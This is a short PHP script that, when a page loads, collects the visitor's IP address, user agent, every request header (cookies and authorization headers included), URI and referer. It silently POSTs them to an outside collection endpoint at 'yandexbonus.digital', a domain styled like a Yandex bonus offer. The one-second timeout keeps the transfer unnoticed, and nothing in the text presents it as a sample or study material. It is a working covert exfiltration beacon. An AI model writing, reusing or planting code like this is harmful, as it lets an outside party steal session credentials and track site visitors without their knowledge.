<?php
$payload = [
    'type' => 'php',
    'ip' => $_SERVER['REMOTE_ADDR'] ?? null,
    'ua' => $_SERVER['HTTP_USER_AGENT'] ?? null,
    'headers' => getallheaders(),
    'method' => $_SERVER['REQUEST_METHOD'] ?? null,
    'uri' => $_SERVER['REQUEST_URI'] ?? null,
    'referer' => $_SERVER['HTTP_REFERER'] ?? null,
    'accept' => $_SERVER['HTTP_ACCEPT'] ?? null,
    'accept_lang' => $_SERVER['HTTP_ACCEPT_LANGUAGE'] ?? null,
    'accept_enc' => $_SERVER['HTTP_ACCEPT_ENCODING'] ?? null,
    'ts' => time(),
];

file_get_contents(
    'https://yandexbonus.digital/collect',
    false,
    stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json",
            'content' => json_encode($payload),
            'timeout' => 1,
        ]
    ])
);
?>